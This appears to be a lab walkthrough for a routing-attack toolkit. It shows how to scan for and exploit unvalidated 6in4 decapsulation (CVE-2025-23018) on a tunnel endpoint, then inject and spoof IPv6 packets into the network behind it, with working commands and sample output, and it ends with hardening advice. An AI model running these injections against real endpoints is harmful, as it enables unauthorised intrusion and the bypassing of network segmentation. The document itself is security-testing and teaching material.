# 6in4 / SIT tunnel-injection walkthrough

Prove that a 6in4 tunnel endpoint decapsulates **unvalidated** 6in4 (proto 41) and
routes the inner **IPv6** packet into the network behind it (CVE-2025-23018, the
IPv6-inner member of CERT/CC VU#199397), from a host that is **not** the tunnel
peer. This is the IPv6-inner sibling of the IP-in-IP lab — the same
decapsulate-and-route flaw, with an inner IPv6 packet and ICMPv6.

## Topology

```
  site A behind r1                           site B behind r2 (victim)
   hostA 2001:db8:10::11                       hostB 2001:db8:20::11
      |                                            |
     r1 (FRR) --- underlay 172.31.31.0/24 ----- r2 (FRR)
      |        dual-stack 2001:db8:31::/64          |
      |     6in4 tun0 2001:db8:ff::1 <-> ::2         |
      |            OSPFv3 over the tunnel            |
      +------------------- sw (L2) ------------------+
                            |
         attacker 172.31.31.66 / 2001:db8:31::66  (underlay, not the peer)
```

`r1` and `r2` are a legitimate site-to-site pair: a 6in4 tunnel (`tun0`) carrying
IPv6 over the `172.31.31.0/24` underlay, OSPFv3 riding the tunnel so the two IPv6
sites reach each other. The underlay is **dual-stack** — a 6in4 attacker needs an
IPv6 source the interior can route a reply back to, exactly what a real 6in4 broker
already provides. The attacker sits on the underlay but is **not** `r1`.

The vulnerability is on `r2`: like the devices in CVE-2025-23018 it has the
catch-all `sit0` fallback up and IPv6 forwarding on, so it decapsulates 6in4 from
**any** source (not just its peer `r1`) and routes the inner IPv6 packet onward.

## Run it

```bash
docker build -t routopsy -f ../../../routopsy-toolkit/Dockerfile ../../../routopsy-toolkit
./deploy.sh          # loads the host sit module, deploys the lab
```

Baseline — the legitimate tunnel works:

```bash
sudo docker exec clab-routopsysit-r1 vtysh -c 'show ipv6 ospf6 neighbor'   # 2.2.2.2 Full
sudo docker exec clab-routopsysit-hostA ping6 -c2 2001:db8:20::11          # A -> B over the tunnel
```

## Scan — does r2 decapsulate unvalidated 6in4?

```bash
sudo docker exec clab-routopsysit-attacker \
  routopsy --sit-scan 172.31.31.2 --interface eth1 --sit-overlay 2001:db8:20::/64 --scan-timeout 3
```

The attacker wraps an ICMPv6 echo in an outer IPv4 header (proto 41) to `r2`, with
the **inner IPv6 source set to its own address** (`2001:db8:31::66`) and the inner
destination a host in site B. If `r2` decapsulates and routes, the echo reply comes
back to the attacker **un-encapsulated** — the proof:

```
[+]172.31.31.2 decapsulated our 6in4 - 2001:db8:20::1 replied

[+]172.31.31.2 decapsulates unvalidated 6in4 (CVE-2025-23018):
    inner target 2001:db8:20::1 -> 2001:db8:20::1 answered
    => you can inject inner IPv6 packets into the network behind 172.31.31.2.
```

`--sit-overlay` probes the first host (`::1`) of the IPv6 subnet behind the
endpoint. You can instead point `--sit-inner-target` at a single internal IPv6.

## Inject into the far network (`--sit-inject`)

Because `r2` decapsulates from a non-peer source, the attacker can inject any inner
IPv6 packet into site B. With your own address as the inner source it round-trips —
a live foothold you can confirm with `--sit-listen`:

```bash
sudo docker exec clab-routopsysit-attacker \
  routopsy --sit-inject 172.31.31.2 --interface eth1 \
           --sit-inner-target 2001:db8:20::11 --sit-count 3 --sit-listen 3
# [+]Live foothold: 2001:db8:20::11 replied (3 reply/replies) -> 172.31.31.2
#    decapsulates and routes your traffic inward.
```

With `--sit-spoof-src` you forge a **trusted internal** IPv6 source — the packet
appears inside site B to originate from a host the segment trusts (one-way; replies
route to the forged address, not to you):

```bash
# Watch inside site B:
sudo docker exec clab-routopsysit-hostB tcpdump -ni eth1 icmp6 &

sudo docker exec clab-routopsysit-attacker \
  routopsy --sit-inject 172.31.31.2 --interface eth1 \
           --sit-inner-target 2001:db8:20::11 --sit-spoof-src 2001:db8:10::11
```

hostB — inside a segment the attacker cannot route to — logs
`2001:db8:10::11 > 2001:db8:20::11: ICMP6 echo request`. Segmentation crossed with a
crafted frame, sourced from a spoofed internal IPv6.

```bash
./destroy.sh
```

## Next phase — routing follow-through

The IPv6 routing follow-through (a kernel `sit` netdev so routopsy's engine peers
**IPv6 BGP / OSPFv3** over the decap, the 6in4 analogue of `--ipip-connect`) is a
later phase — it is an IPv6 control-plane lift on top of this scan + inject base.
The same return-path asymmetry will apply: the endpoint has no tunnel back, so
replies return un-encapsulated and TCP-based (MP-)BGP tolerates it where
interface-bound OSPFv3 will not.

## Preconditions (why a real endpoint may resist)

- You need IPv4 reachability to the endpoint's 6in4 address, **and** an IPv6 source
  the interior can route a reply back to (a dual-stack underlay or a broker-assigned
  prefix — otherwise the round-trip scan sees nothing, though one-way inject still
  lands).
- The endpoint must decapsulate without validating the tunnel source — the
  CVE-2025-23018 behaviour. A strict point-to-point tunnel bound to a specific
  `remote` peer rejects a third-party source; the permissive/fallback `sit0`
  configuration does not.

## Hardening

- Bind 6in4 tunnels to a specific peer and **drop proto 41 from any other source**
  (per-tunnel source checks; disable the catch-all `sit0` fallback — `ip link set
  sit0 down`, or don't load the `sit` module).
- Filter IP protocol 41 at the perimeter to only the known tunnel peers.
- Prefer authenticated/encrypted tunnels (IPsec) over bare 6in4.
- Protect the internal IPv6 routing plane with protocol authentication.

> Only probe and inject into endpoints you are authorised to test.
